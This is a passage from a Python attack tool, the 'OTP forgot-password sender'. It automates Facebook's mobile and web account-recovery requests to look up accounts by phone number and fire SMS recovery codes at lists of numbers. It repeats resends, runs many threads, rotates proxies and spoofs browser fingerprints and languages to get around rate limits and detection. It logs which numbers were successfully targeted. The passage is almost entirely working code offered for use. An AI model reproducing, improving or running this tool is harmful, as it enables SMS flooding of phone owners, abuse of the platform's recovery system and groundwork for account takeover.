            c3 = re.findall(r"[\w\-]{50,}\|arm", t3)
            cd3 = c3[-1] if c3 else cd2
            pr = json.dumps({"server_params": {
                "device_id": None, "auth_method": "password",
                "is_auth_method_rejected": 1, "auth_method_async_params": asyncp,
                "INTERNAL__latency_qpl_marker_id": 36707139,
                "INTERNAL__latency_qpl_instance_id": int(time.time() * 100000),
                "family_device_id": None, "waterfall_id": wf,
                "offline_experiment_group": None, "layered_homepage_experiment_group": None,
                "is_platform_login": 0, "is_from_logged_in_switcher": 0,
                "is_from_logged_out": 0, "access_flow_version": "pre_mt_behavior",
                "login_surface": "account_recovery",
                "login_entry_point": "account_recovery", "context_data": cd3},
                "client_input_params": {"zero_balance_state": "", "android_build_type": "",
                                        "cloud_trust_token": None, "network_bssid": None,
                                        "lois_settings": {"lois_token": ""}, "aac": ""}})
            r4 = s.post("https://m.facebook.com/async/wbloks/fetch/?appid=com.bloks.www.caa.ar.auth_method.async&type=action&__bkv=" + tk["bkv"],
                        headers=post_h, data={**base, "__req": "g", "params": pr},
                        timeout=cfg["timeout"])
            t4 = r4.text
            c4 = re.findall(r"[\w\-]{50,}\|arm", t4)
            cur = c4[-1] if c4 else cd3

        iscr = re.search(r'INTERNAL_INFRA_screen_id["\s:]+([a-z0-9]+:\d+)', t4)
        iscr = iscr.group(1) if iscr else "jm929a:2"
        pi = json.dumps({"params": json.dumps({
            "server_params": {
                "device_id": None, "waterfall_id": wf, "is_platform_login": 0,
                "is_from_logged_out": 0, "access_flow_version": "pre_mt_behavior",
                "login_surface": "account_recovery",
                "login_entry_point": "account_recovery",
                "back_nav_action": "BACK", "INTERNAL_INFRA_screen_id": iscr,
                "context_data": cur},
            "client_input_params": {"lois_settings": {"lois_token": ""},
                                    "machine_id": "", "zero_balance_state": "",
                                    "aac": ""}})})
        r5 = s.post("https://m.facebook.com/async/wbloks/fetch/?appid=com.bloks.www.caa.ar.initiate_view&type=app&__bkv=" + tk["bkv"],
                    headers=post_h, data={**base, "__req": "h", "params": pi},
                    timeout=cfg["timeout"])
        t5 = r5.text
        if any(x in t5.lower() for x in MULTI_SIG):
            return "FAIL", "multiple accounts"
        if "phone" not in t5.lower() and "sms" not in t5.lower():
            return "NOSMS", "no phone option"

        m5 = re.search(r'\\"([A-Za-z0-9_\-]{100,}(?:\\\||\|)arm)\\" \([^\)]+\(dkc \\"is_loading\\"\) \(dkc \\"([^"\\]+)\\"\)', t5)
        if m5:
            cd5 = m5.group(1).replace("\\|", "|")
            load = m5.group(2)
        else:
            a5 = re.findall(r"[\w\-]{50,}\|arm", t5)
            cd5 = a5[-1] if a5 else cur
            load = "2;1ki7cfc3a7;0"

        po = json.dumps({"server_params": {
            "device_id": None, "event_request_id": str(uuid.uuid4()),
            "login_type": "FB_SSO", "auth_options": ["phone", "password", "whatsapp"],
            "lara_usage": 0, "is_feta_auth_option": 0,
            "INTERNAL__latency_qpl_marker_id": 36707139,
            "INTERNAL__latency_qpl_instance_id": int(time.time() * 100000),
            "family_device_id": None, "waterfall_id": wf,
            "offline_experiment_group": None, "layered_homepage_experiment_group": None,
            "is_platform_login": 0, "is_from_logged_in_switcher": 0,
            "is_from_logged_out": 0, "access_flow_version": "pre_mt_behavior",
            "login_surface": "account_recovery", "login_entry_point": "account_recovery",
            "context_data": cd5, "serialized_states": {"is_loading": load}},
            "client_input_params": {
                "family_device_id": "", "machine_id": "", "zero_balance_state": "",
                "auth_option": "phone", "android_build_type": "",
                "selected_phone_number_index": -1,
                "selected_xapp_contactpoint_index": -1,
                "selected_encrypted_bloks_xapp_cp_lookup_data": "",
                "cloud_trust_token": None, "network_bssid": None,
                "lois_settings": {"lois_token": ""}, "aac": ""}})
        url_send = ("https://m.facebook.com/async/wbloks/fetch/"
                    "?appid=com.bloks.www.caa.ar.auth_option_selection.async&type=action&__bkv=" + tk["bkv"])
        r6 = s.post(url_send, headers=post_h,
                    data={**base, "__req": "n", "params": po},
                    timeout=cfg["timeout"])
        t6 = r6.text

        if "initiate_view_code_send_success" in t6 or "CODE_ENTRY" in t6:
            note = ""
            for i in range(1, max(0, int(cfg["resend"])) + 1):
                lo = float(cfg.get("resend_wait_min", 28))
                hi = float(cfg.get("resend_wait_max", 48))
                time.sleep(random.uniform(min(lo, hi), max(lo, hi)))
                try:
                    rr = s.post(url_send, headers=post_h,
                                data={**base, "__req": b36(30 + i), "params": po},
                                timeout=cfg["timeout"])
                    if "code_send_success" in rr.text or "CODE_ENTRY" in rr.text:
                        note += "r%d ok " % i
                    else:
                        note += "r%d skip " % i
                except Exception:
                    note += "r%d err " % i
            return "SENT", (note.strip() or "sent")
        if "sms_drop_toast_shown" in t6 or "We can't send SMS" in t6:
            return "CAP", "sms cooldown"
        if "generic_error_dialog_shown" in t6 or "something went wrong" in t6.lower():
            return "FAIL", "sms rejected"
        return "FAIL", "trigger failed (%s)" % t6[:40].replace("\n", " ")
    except Exception as e:
        msg = "%s: %s" % (type(e).__name__, str(e)[:60])
        return ("PXY" if is_proxy_err(msg) else "ERR"), msg
    finally:
        try:
            s.close()
        except Exception:
            pass

# ─────────────────────────── WEB ENGINE ───────────────────────────
def engine_web(num, cfg, px):
    clean = re.sub(r"\D", "", num)
    cc = cc_of(clean)
    num_iso = iso_of(cc)
    prof, _ = pick_profile(cfg)
    lang0, _loc0 = pick_lang(cfg, cc)
    s = new_session(cfg, px, prof, lang0)
    wf = str(uuid.uuid4())

    try:
        ref = warmup(s, cfg, lang0, random.choice(CHAINS_W))

        ip_cc = geo_probe(s, cfg, lang0)
        if ip_cc and px:
            set_geo(px, ip_cc)
        if ip_cc and cfg.get("strict_geo") and not geo_ok(ip_cc, num_iso):
            return "GEO", "ip %s vs num %s" % (ip_cc, num_iso)

        lang, _loc = pick_lang(cfg, cc, ip_cc)

        r0 = s.get("https://www.facebook.com/recover/initiate/?ars=facebook_login",
                   timeout=cfg["timeout"], allow_redirects=False,
                   headers={"referer": ref, "accept-language": lang,
                            "sec-fetch-site": "same-origin"})
        loc = r0.headers.get("location", "")
        m = re.search(r"[?&]ci=([^&]+)", loc)
        ci = unquote(m.group(1)) if m else ""
        if not loc:
            loc = "https://www.facebook.com/login/identify/?ctx=recover"
        elif loc.startswith("/"):
            loc = "https://www.facebook.com" + loc

        rp = s.get(loc, timeout=cfg["timeout"], allow_redirects=True,
                   headers={"accept-language": lang, "referer": ref})
        html = rp.text
        lsd = _ex([r'"LSD",\[\],\{"token":"([^"]+)"\}',
                   r'name="lsd" value="([^"]+)"'], html)
        if not lsd:
            return "ERR", "no lsd (web)"
        hsi = _ex([r'"hsi":"(\d+)"'], html, "7707976571227258113")
        hs = _ex([r'"haste_session":"([^"]+)"'], html,
                 "20771.HYP:comet_loggedout_pkg.2.1...0")
        rev = _ex([r'"server_revision":(\d+)'], html, "1054623785")
        dyn = ("7xe6E5q5U5ObwKBAg5S1Dxu13w8CewSwMwNw9G2S0im3y4o0B-q1ew6ywaq0B04o5-0Bo7O2l0Fwqo31w"
               "9O0H8-U2zxe2GewbS361qw8Xwn82Lw6OyES1Tw8W0Lo6-0Co1kU1bo8Xw8S0QU3yw")

        h = {
            "host": "www.facebook.com", "user-agent": s.headers.get("user-agent"),
            "accept": "*/*", "accept-language": lang,
            "content-type": "application/x-www-form-urlencoded",
            "origin": "https://www.facebook.com", "referer": loc,
            "x-fb-friendly-name": "CAAFBAccountSearchViewQuery",
            "x-fb-lsd": lsd,
            "sec-fetch-site": "same-origin", "sec-fetch-mode": "cors",
            "sec-fetch-dest": "empty",
        }
        base = {"__a": "1", "__user": "0", "__comet_req": "15", "__hs": hs,
                "__rev": rev, "__hsi": hsi, "__dyn": dyn, "__csr": "",
                "__spin_r": rev, "__spin_b": "trill", "__spin_t": str(int(time.time())),
                "jazoest": jazoest(lsd), "lsd": lsd,
                "fb_api_caller_class": "RelayModern", "server_timestamps": "true"}

        def gql(name, doc, variables):
            d = dict(base)
            d["fb_api_req_friendly_name"] = name
            d["doc_id"] = doc
            d["variables"] = json.dumps(variables)
            h2 = dict(h)
            h2["x-fb-friendly-name"] = name
            r = s.post("https://www.facebook.com/api/graphql/", headers=h2,
                       data=d, timeout=cfg["timeout"])
            t = r.text
            if "for (;;);" in t:
                t = t.split("for (;;);", 1)[1]
            return json.loads(t)

        j1 = gql("CAAFBAccountSearchViewQuery", "29078541985133425",
                 {"params": {"cipher_text": ci, "context": "recover",
                             "event_request_id": str(uuid.uuid4()), "friend_name": "",
                             "search_query": num, "waterfall_id": wf}})
        res = (j1.get("data") or {}).get("caa_ar_fb_account_search") or {}
        accts, redir = res.get("accounts") or [], res.get("redirect_uri") or ""
        if not redir and not accts and not num.startswith("+"):
            j1 = gql("CAAFBAccountSearchViewQuery", "29078541985133425",
                     {"params": {"cipher_text": ci, "context": "recover",
                                 "event_request_id": str(uuid.uuid4()), "friend_name": "",
                                 "search_query": "+" + clean, "waterfall_id": wf}})
            res = (j1.get("data") or {}).get("caa_ar_fb_account_search") or {}
            accts, redir = res.get("accounts") or [], res.get("redirect_uri") or ""
        if not redir and not accts:
            return "NOACC", "not found"
        if len(accts) > 1 and not redir:
            return "FAIL", "multiple accounts"

        m2 = re.search(r"ci=([^&]+)", redir)
        init_ci = unquote(m2.group(1)) if m2 else ci
        h["referer"] = ("https://www.facebook.com" + redir) if redir.startswith("/") else redir

        j2 = gql("CAAFBARInitiateViewRootQuery", "29837221349198119",
                 {"params": {"cipher": init_ci,
                             "login_ids": {"waterfall_id": wf}, "waterfall_id": wf}})
        iv = (j2.get("data") or {}).get("caa_ar_fb_initiate_view") or {}
        cipher = iv.get("cipher") or init_ci
        if not cipher:
            return "NOSMS", "recovery options unavailable"

        j3 = gql("useCAASendRecoveryCodeMutation", "25714184854871712",
                 {"input": {"actor_id": "0", "client_mutation_id": "1",
                            "access_flow_version": "pre_mt_behavior", "cipher": cipher,
                            "event_request_id": str(uuid.uuid4()),
                            "recover_method": "send_sms:0", "waterfall_id": wf},
                  "scale": 1})
        cr = (j3.get("data") or {}).get("caa_ar_fb_send_confirmation_code") or {}
        red = cr.get("redirect_uri") or ""
        err = cr.get("error_message")

        if "/recover/code/" in red or (red and not err):
            mc = re.search(r"ci=([^&]+)", red)
            cci = unquote(mc.group(1)) if mc else cipher
            try:
                s.get(("https://www.facebook.com" + red) if red.startswith("/") else red,
                      timeout=cfg["timeout"], allow_redirects=True,
                      headers={"accept-language": lang, "referer": loc})
            except Exception:
                pass
            note = ""
            for i in range(1, max(0, int(cfg["resend"])) + 1):
                lo = float(cfg.get("resend_wait_min", 28))
                hi = float(cfg.get("resend_wait_max", 48))
                time.sleep(random.uniform(min(lo, hi), max(lo, hi)))
                try:
                    jr = gql("useCAACodeResendMutation", "26721695507419072",
                             {"input": {"actor_id": "0",
                                        "client_mutation_id": str(i + 2),
                                        "access_flow_version": "pre_mt_behavior",
                                        "cipher": cci, "waterfall_id": wf},
                              "scale": 1})
                    ok = ((jr.get("data") or {}).get("caa_ar_code_entry_resend") or {}).get("resend_success")
                    note += ("r%d ok " if ok else "r%d skip ") % i
                except Exception:
                    note += "r%d err " % i
            return "SENT", (note.strip() or "sent")
        if err:
            e = str(err).lower()
            if "too many" in e or "limit" in e:
                return "CAP", err
            return "FAIL", err
        return "FAIL", "send failed"
    except Exception as e:
        msg = "%s: %s" % (type(e).__name__, str(e)[:60])
        return ("PXY" if is_proxy_err(msg) else "ERR"), msg
    finally:
        try:
            s.close()
        except Exception:
            pass

# ─────────────────────────── storage ───────────────────────────
def save_result(num, status, note):
    try:
        with open(RESULT_FILE, "a", encoding="utf-8") as f:
            f.write("%s|%s|%s\n" % (num, status, note or ""))
        _chmod600(RESULT_FILE)
    except Exception:
        pass
    if status == "SENT":
        try:
            seen = False
            if os.path.exists(SENT_FILE):
                with open(SENT_FILE, encoding="utf-8", errors="ignore") as f:
                    seen = any(l.strip() == num for l in f)
            if not seen:
                with open(SENT_FILE, "a", encoding="utf-8") as f:
                    f.write(num + "\n")
                _chmod600(SENT_FILE)
        except Exception:
            pass

def load_numbers_file(path):
    out = []
    try:
        with open(path, errors="ignore") as f:
            for l in f:
                d = re.sub(r"\D", "", l)
                if d and ("+" + d) not in out:
                    out.append("+" + d)
    except Exception as e:
        dlog("load %s" % e)
    return out

def load_done():
    try:
        with open(RESULT_FILE, encoding="utf-8", errors="ignore") as f:
            return {l.split("|")[0].strip() for l in f if l.strip()}
    except Exception:
        return set()

# ─────────────────────────── worker ───────────────────────────
TAGS = {"SENT": ("[ OTP SENT ]", OKGOLD), "NOACC": ("[ NO ACCOUNT ]", BRONZE),
        "NOSMS": ("[ NO SMS ]", AMBER), "CAP": ("[ RATE LIMIT ]", AMBER),
        "GEO": ("[ IP MISMATCH ]", CY), "PXY": ("[ BAD PROXY ]", AMBER),
        "FAIL": ("[ FAIL ]", BURNT), "ERR": ("[ ERROR ]", BURNT)}

def handle(num, cfg):
    bump("total")
    num = normalize_num(num, cfg)
    if len(re.sub(r"\D", "", num)) < 8:
        bump("noacc"); bump("done")
        save_result(num or "?", "NOACC", "bad number")
        with lock:
            w("  %s%s%s  [ NO ACCOUNT ]  %sbad number%s" % (BRONZE, num or "?", R, DIM, R))
        return "NOACC"

    num_iso = iso_of(cc_of(num))
    tries = max(1, int(cfg["retries"]) + 1)
    pxy_try = 0
    geo_try = 0
    attempt = 0
    last = ("ERR", "no attempt")

    while attempt < tries:
        px = next_proxy(cfg, num_iso)
        try:
            fn = engine_web if cfg["engine"] == "web" else engine_mobile
            st, note = fn(num, cfg, px)
        except Exception as e:
            msg = "%s: %s" % (type(e).__name__, str(e)[:60])
            st, note = ("PXY" if is_proxy_err(msg) else "ERR"), msg
        finally:
            release_proxy(px)
        last = (st, note)

        if st == "PXY":
            mark_fail(px)
            if cfg["proxy_mode"] == "file" and pxy_try < 8 and count_alive():
                pxy_try += 1
                time.sleep(random.uniform(0.3, 1.0))
                continue
        if st == "GEO":
            if cfg["proxy_mode"] == "file" and geo_try < 8 and count_alive():
                geo_try += 1
                continue

        attempt += 1
        if st in ("SENT", "NOACC", "NOSMS", "CAP"):
            break
        if attempt < tries:
            time.sleep(random.uniform(1.5, 3.5))

    st, note = last
    key = st.lower()
    bump(key if key in stats else "err")
    bump("done")
    save_result(num, st, note)
    tag, col = TAGS.get(st, TAGS["ERR"])
    with lock:
        w("  %s%s%s  %s  %s" % (col, num, R, tag, DIM + note[:46] + R))
    return st

def run_batch(nums, cfg):
    nums = [n for n in dict.fromkeys(nums) if n]
    if not nums:
        w(BURNT + "  no numbers." + R); pause(); return
    stats.update({k: 0 for k in stats})
    clr()
    w(B + GOLD + "  ENGINE STARTED" + R); rule()
    w(GY + "  engine : " + R + BRIGHT + cfg["engine"] + R +
      GY + "   threads: " + R + BRIGHT + str(cfg["threads"]) + R)
    w(GY + "  browser: " + R + BRIGHT + cfg["browser"] + R +
      GY + "   ip: " + R + BRIGHT + cfg["proxy_mode"] + R)
    w(GY + "  geo    : " + R + BRIGHT + ("strict" if cfg["strict_geo"] else "off") + R +
      GY + "   resend: " + R + BRIGHT + str(cfg["resend"]) + R)
    w(GY + "  queue  : " + R + GOLD + str(len(nums)) + R)

    if cfg["proxy_mode"] == "file":
        if not proxy_list:
            w(AMBER + "  warning: proxies.txt empty -> direct mode" + R)
        else:
            w(GY + "  scanning proxies..." + R, end="")
            alive, dead = prescan_proxies()
            w("\r" + GY + "  proxies: " + R + OKGOLD + str(alive) + R +
              GY + " alive / " + R + BURNT + str(dead) + R + GY + " dead" + R)
            if not alive:
                w(AMBER + "  no working proxy -> direct mode" + R)
    rule(); w()

    def job(n):
        time.sleep(random.uniform(0, cfg["delay"]))
        try:
            return handle(n, cfg)
        except Exception as e:
            dlog("job %s" % e)
            return "ERR"

    with ThreadPoolExecutor(max_workers=max(1, int(cfg["threads"]))) as ex:
        list(ex.map(job, nums))

    rule("━", WIDTH + 2, GOLD)
    w(B + "  DONE  " + R + OKGOLD + "%d sent" % stats["sent"] + R + GY + "  " + R +
      BRONZE + "%d noacc" % stats["noacc"] + R + GY + "  " + R +
      AMBER + "%d cap" % stats["cap"] + R + GY + "  " + R +
      CY + "%d geo" % stats["geo"] + R + GY + "  " + R +
      AMBER + "%d proxy" % stats["pxy"] + R + GY + "  " + R +
      BURNT + "%d fail" % (stats["fail"] + stats["err"]) + R)
    rule("━", WIDTH + 2, GOLD)
    w(GY + "  results: " + R + DIM + RESULT_FILE + R)
    w(GY + "  sent   : " + R + DIM + SENT_FILE + R)
    pause()

# ─────────────────────────── ui ───────────────────────────
BANNER = [" ███████╗██╗██╗   ██╗ █████╗ ███╗   ███╗",
          " ██╔════╝██║╚██╗ ██╔╝██╔══██╗████╗ ████║",
          " ███████╗██║ ╚████╔╝ ███████║██╔████╔██║",
          " ╚════██║██║  ╚██╔╝  ██╔══██║██║╚██╔╝██║",
          " ███████║██║   ██║   ██║  ██║██║ ╚═╝ ██║",
          " ╚══════╝╚═╝   ╚═╝   ╚═╝  ╚═╝╚═╝     ╚═╝"]

def banner():
    global WIDTH
    WIDTH = _tw()
    clr()
    for ln, c in zip(BANNER, [BRIGHT, BRIGHT, GOLD, AMBER, BRONZE, BRONZE]):
        w(B + c + ln + R)
    w()
    w(B + AMBER + "        O T P" + R + GY + "  |  forgot-password sender" + R)
    rule("━", WIDTH + 2, GOLD)
    w(GY + "  engine: " + R + BRIGHT + ("mobile CAA" if HAVE_CFFI else "mobile (requests)") +
      R + GY + " · " + R + OKGOLD + "v1.3" + R)
    rule("━", WIDTH + 2, GOLD)
    w()

def btop(): w(GY + " ┌" + "─" * WIDTH + "┐" + R)
def bsep(): w(GY + " ├" + "─" * WIDTH + "┤" + R)
def bbot(): w(GY + " └" + "─" * WIDTH + "┘" + R)

def menu(cfg):
    banner()
    items = [
        ("1", OKGOLD, "Forget OTP (numbers.txt)"),
        ("2", BRIGHT, "Forget OTP (paste numbers)"),
        ("3", GOLD, "Load numbers from path"),
        ("4", GOLD, "Settings"),
        ("5", GOLD, "Language"),
        ("6", GOLD, "IP / proxy"),
        ("7", GOLD, "Diagnose"),
        ("8", GOLD, "Show results"),
        ("0", BURNT, "Exit"),
    ]
    btop()
    w(GY + " │" + R + B + GOLD + " MAIN MENU" + R + " " * (WIDTH - 10) + GY + "│" + R)
    bsep()
    for k, col, label in items:
        line = " [%s]  %s" % (k, label)
        w(GY + " │" + R + col + line + R + " " * max(1, WIDTH - len(line)) + GY + "│" + R)
        if k == "1":
            n = len(load_numbers_file(NUMBER_FILE)) if os.path.exists(NUMBER_FILE) else 0
            line = "      file: %d nums · eng: %s · br: %s" % (n, cfg["engine"], cfg["browser"])
            w(GY + " │" + R + DIM + line + R + " " * max(1, WIDTH - len(line)) + GY + "│" + R)
    bbot()
    w()
    try:
        return input(AMBER + "  > Choose : " + R).strip().lower()
    except EOFError:
        return "0"

# ─────────── pre-flight: browser -> proxy -> send ───────────
def step_browser(cfg):
    banner()
    w(B + GOLD + "  STEP 1 / 2   SELECT BROWSER" + R); rule()
    for i, k in enumerate(BROWSER_ORDER, 1):
        w(GY + "  %d  " % i + R + BRIGHT + BROWSERS[k]["label"] + R)
    w(GY + "  %d  " % (len(BROWSER_ORDER) + 1) + R + OKGOLD + "random (different per number)" + R)
    w()
    w(GY + "  now: " + R + BRIGHT + cfg["browser"] + R)
    w()
    c = input(AMBER + "  choose, Enter=keep : " + R).strip()
    if c == str(len(BROWSER_ORDER) + 1):
        cfg["browser"] = "random"
    elif c.isdigit() and 1 <= int(c) <= len(BROWSER_ORDER):
        cfg["browser"] = BROWSER_ORDER[int(c) - 1]
    save_cfg(cfg)

def step_proxy(cfg):
    while True:
        banner()
        w(B + GOLD + "  STEP 2 / 2   IP / PROXY" + R); rule()
        w(GY + "  1  direct  (own mobile data / no proxy)" + R)
        w(GY + "  2  file    (rotate proxies.txt)" + R)
        w(GY + "  3  single  (one fixed proxy)" + R)
        w(GY + "  4  test proxies" + R)
        w()
        good, bad = proxy_report()
        w(GY + "  now    : " + R + BRIGHT + cfg["proxy_mode"] + R)
        w(GY + "  parsed : " + R + OKGOLD + str(good) + R + GY + " ok / " +
          R + BURNT + str(bad) + R + GY + " bad" + R)
        if proxy_list:
            w(GY + "  alive  : " + R + OKGOLD + str(count_alive()) + R +
              GY + " / " + R + str(len(proxy_list)) + R)
        if cfg["proxy_single"]:
            w(GY + "  single : " + R + DIM + (parse_proxy(cfg["proxy_single"]) or "invalid") + R)
        w()
        w(DIM + "  accepted: host:port | host:port:user:pass | user:pass@host:port" + R)
        w(DIM + "            host|port|user|pass | http:// | socks5://" + R)
        w()
        c = input(AMBER + "  choose, Enter=keep : " + R).strip()
        if c == "1":
            cfg["proxy_mode"] = "direct"
            save_cfg(cfg); return
        if c == "2":
            cfg["proxy_mode"] = "file"
            save_cfg(cfg)
            w(GY + "  scanning..." + R, end="")
            alive, dead = prescan_proxies()
            w("\r" + GY + "  proxies: " + R + OKGOLD + str(alive) + R +
              GY + " alive / " + R + BURNT + str(dead) + R + GY + " dead" + R)
            if not alive:
                w(BURNT + "  no working proxy - fix proxies.txt" + R)
            pause(); return
        if c == "3":
            p = input(GY + "  proxy (any format) : " + R).strip()
            pp = parse_proxy(p)
            if pp:
                cfg["proxy_single"] = pp
                cfg["proxy_mode"] = "single"
                save_cfg(cfg)
                w(GY + "  testing..." + R)
                try:
                    r = plain_requests.get("https://ipinfo.io/json",
                                           proxies={"http": pp, "https": pp},
                                           timeout=10, verify=False)
                    j = r.json()
                    set_geo(pp, (j.get("country") or "").upper())
                    w(OKGOLD + "  alive: " + str(j.get("country")) + " " + str(j.get("ip")) + R)
                except Exception as e:
                    mark_dead(pp)
                    w(BURNT + "  dead: " + str(e)[:50] + R)
                pause(); return
            w(BURNT + "  invalid proxy format" + R); pause()
        if c == "4":
            screen_proxytest()
            continue
        if not c:
            return

def preflight(cfg, title):
    banner()
    w(B + GOLD + "  " + title + R); rule()
    w(GY + "  browser : " + R + BRIGHT + cfg["browser"] + R)
    w(GY + "  ip mode : " + R + BRIGHT + cfg["proxy_mode"] + R)
    if proxy_list:
        w(GY + "  alive   : " + R + OKGOLD + str(count_alive()) + R + GY + " / " + R +
          str(len(proxy_list)) + R)
    w()
    w(GY + "  Enter = start now   ·   b = browser   ·   p = proxy   ·   0 = back" + R)
    w()
    c = input(AMBER + "  > " + R).strip().lower()
    if c == "0":
        return False
    if c == "b":
        step_browser(cfg)
        return preflight(cfg, title)
    if c == "p":
        step_proxy(cfg)
        return preflight(cfg, title)
    return True

def screen_settings(cfg):
    banner()
    w(B + GOLD + "  SETTINGS" + R); rule()
    w(GY + "  engine   : " + R + BRIGHT + cfg["engine"] + R)
    w(GY + "  browser  : " + R + BRIGHT + cfg["browser"] + R)
    w(GY + "  lang     : " + R + BRIGHT + cfg["lang_mode"] + R)
    w(GY + "  ip mode  : " + R + BRIGHT + cfg["proxy_mode"] + R)
    w(GY + "  threads  : " + R + BRIGHT + str(cfg["threads"]) + R)
    w(GY + "  delay    : " + R + BRIGHT + str(cfg["delay"]) + R)
    w(GY + "  timeout  : " + R + BRIGHT + str(cfg["timeout"]) + R)
    w(GY + "  resend   : " + R + BRIGHT + str(cfg["resend"]) + R)
    w(GY + "  resend wt: " + R + BRIGHT + "%s-%ss" % (cfg["resend_wait_min"], cfg["resend_wait_max"]) + R)
    w(GY + "  strict ip: " + R + BRIGHT + str(cfg["strict_geo"]) + R)
    w(GY + "  def cc   : " + R + BRIGHT + str(cfg["default_cc"]) + R)
    w(GY + "  rotateUA : " + R + BRIGHT + str(cfg["rotate_ua"]) + R)
    w(GY + "  retries  : " + R + BRIGHT + str(cfg["retries"]) + R)
    w()
    e = input(GY + "  engine mobile/web [Enter=keep] : " + R).strip().lower()
    if e in ("mobile", "web"):
        cfg["engine"] = e
    t = input(GY + "  threads [Enter=keep] : " + R).strip()
    if t.isdigit():
        cfg["threads"] = max(1, int(t))
    d = input(GY + "  delay sec [Enter=keep] : " + R).strip()
    if d.replace(".", "", 1).isdigit():
        cfg["delay"] = float(d)
    to = input(GY + "  timeout [Enter=keep] : " + R).strip()
    if to.isdigit():
        cfg["timeout"] = max(10, int(to))
    rs = input(GY + "  resend count [Enter=keep] : " + R).strip()
    if rs.isdigit():
        cfg["resend"] = max(0, int(rs))
    rl = input(GY + "  resend wait min sec [Enter=keep] : " + R).strip()
    if rl.isdigit():
        cfg["resend_wait_min"] = max(5, int(rl))
    rh = input(GY + "  resend wait max sec [Enter=keep] : " + R).strip()
    if rh.isdigit():
        cfg["resend_wait_max"] = max(cfg["resend_wait_min"], int(rh))
    sg = input(GY + "  strict ip on/off [Enter=keep] : " + R).strip().lower()
    if sg in ("on", "off"):
        cfg["strict_geo"] = sg == "on"
    dc = input(GY + "  default country code (880) [Enter=keep] : " + R).strip()
    if dc.isdigit():
        cfg["default_cc"] = dc
    ru = input(GY + "  rotate UA on/off [Enter=keep] : " + R).strip().lower()
    if ru in ("on", "off"):
        cfg["rotate_ua"] = ru == "on"
    rt = input(GY + "  retries [Enter=keep] : " + R).strip()
    if rt.isdigit():
        cfg["retries"] = max(0, int(rt))
    save_cfg(cfg)
    w(OKGOLD + "  saved." + R); pause()

def screen_lang(cfg):
    banner()
    w(B + GOLD + "  LANGUAGE" + R); rule()
    w(GY + "  1  auto    (follow IP / number country)" + R)
    w(GY + "  2  rotate  (random per request)" + R)
    w(GY + "  3  fixed   (one header)" + R)
    w()
    w(GY + "  now: " + R + BRIGHT + cfg["lang_mode"] + " " + cfg["lang_fixed"] + R)
    w()
    c = input(AMBER + "  choose [1-3, Enter=keep] : " + R).strip()
    if c == "1":
        cfg["lang_mode"] = "auto"
    elif c == "2":
        cfg["lang_mode"] = "rotate"
    elif c == "3":
        cfg["lang_mode"] = "fixed"
        f = input(GY + "  header e.g. en-US / bn-BD : " + R).strip()
        if f:
            cfg["lang_fixed"] = f
    save_cfg(cfg)
    w(OKGOLD + "  saved." + R); pause()

def screen_ip(cfg):
    while True:
        banner()
        w(B + GOLD + "  IP / PROXY" + R); rule()
        w(GY + "  1  direct  (no proxy)" + R)
        w(GY + "  2  file    (rotate proxies.txt)" + R)
        w(GY + "  3  single  (one fixed proxy)" + R)
        w(GY + "  4  change proxy country codes" + R)
        w(GY + "  5  toggle strict ip match" + R)
        w(GY + "  6  test proxies" + R)
        w()
        good, bad = proxy_report()
        w(GY + "  now    : " + R + BRIGHT + cfg["proxy_mode"] + R)
        w(GY + "  strict : " + R + BRIGHT + str(cfg["strict_geo"]) + R)
        w(GY + "  parsed : " + R + OKGOLD + str(good) + R + GY + " ok / " + R + BURNT + str(bad) + R + GY + " bad" + R)
        if proxy_list:
            w(GY + "  alive  : " + R + OKGOLD + str(count_alive()) + R + GY + " / " + R + str(len(proxy_list)) + R)
        if cfg["proxy_single"]:
            w(GY + "  single : " + R + DIM + (parse_proxy(cfg["proxy_single"]) or "invalid") + R)
        w()
        w(DIM + "  accepted: host:port | host:port:user:pass | user:pass@host:port" + R)
        w(DIM + "            host|port|user|pass | http:// | socks5://" + R)
        w()
        c = input(AMBER + "  choose [1-6, Enter=back] : " + R).strip()
        if c == "1":
            cfg["proxy_mode"] = "direct"
        elif c == "2":
            cfg["proxy_mode"] = "file"
        elif c == "3":
            p = input(GY + "  proxy (any format) : " + R).strip()
            if p:
                pp = parse_proxy(p)
                if pp:
                    cfg["proxy_single"] = pp
                    cfg["proxy_mode"] = "single"
                    w(OKGOLD + "  parsed: " + pp + R)
                else:
                    w(BURNT + "  invalid proxy format" + R)
            pause(); save_cfg(cfg); continue
        elif c == "4":
            cc = input(GY + "  new 2-letter code (us/bd/gb) : " + R).strip().lower()
            if len(cc) == 2 and cc.isalpha():
                try:
                    with open(PROXY_FILE) as f:
                        txt = f.read()
                    txt = re.sub(r"_custom_zone_[a-z]{2}_st_", "_custom_zone_%s_st_" % cc, txt)
                    txt = re.sub(r"-region-[a-z]{2}:", "-region-%s:" % cc, txt)
                    txt = re.sub(r"-country-[a-z]{2}:", "-country-%s:" % cc, txt)
                    with open(PROXY_FILE, "w") as f:
                        f.write(txt)
                    w(OKGOLD + "  proxies set to " + cc.upper() + R)
                except Exception as e:
                    w(BURNT + "  %s" % e + R)
            pause(); continue
        elif c == "5":
            cfg["strict_geo"] = not cfg["strict_geo"]
        elif c == "6":
            screen_proxytest(); continue
        elif not c:
            save_cfg(cfg); return
        save_cfg(cfg)
        if c in ("1", "2", "3", "5"):
            w(OKGOLD + "  saved." + R); pause()

def screen_proxytest():
    banner()
    w(B + GOLD + "  PROXY TEST" + R); rule()
    pl = load_proxies()
    if not pl:
        w(BURNT + "  proxies.txt empty or no valid line" + R); pause(); return
    w(GY + "  testing %d proxies..." % len(pl) + R); w()
    ok = 0
    for p in pl[:40]:
        try:
            r = plain_requests.get("https://ipinfo.io/json", proxies={"http": p, "https": p},
                                   timeout=8, verify=False)
            j = r.json()
            set_geo(p, (j.get("country") or "").upper())
            w("  " + OKGOLD + "OK " + R + DIM + p + R + GY + "  -> " + R +
              BRIGHT + str(j.get("country")) + " " + str(j.get("ip")) + R)
            ok += 1
        except Exception as e:
            mark_dead(p)
            w("  " + BURNT + "BAD" + R + DIM + " " + p + R + GY + "  " + str(e)[:40] + R)
    w()
    w(GY + "  alive: " + R + OKGOLD + str(ok) + R + GY + " / " + R + str(len(pl[:40])) + R)
    pause()

def screen_diag(cfg):
    banner()
    w(B + GOLD + "  DIAGNOSE" + R); rule()
    w(GY + "  curl_cffi : " + R + (OKGOLD + "ok" + R if HAVE_CFFI else BURNT + "missing" + R))
    good, bad = proxy_report()
    w(GY + "  proxies   : " + R + OKGOLD + str(good) + R + GY + " ok / " + R + BURNT + str(bad) + R + GY + " bad" + R)
    w(GY + "  numbers   : " + R + BRIGHT +
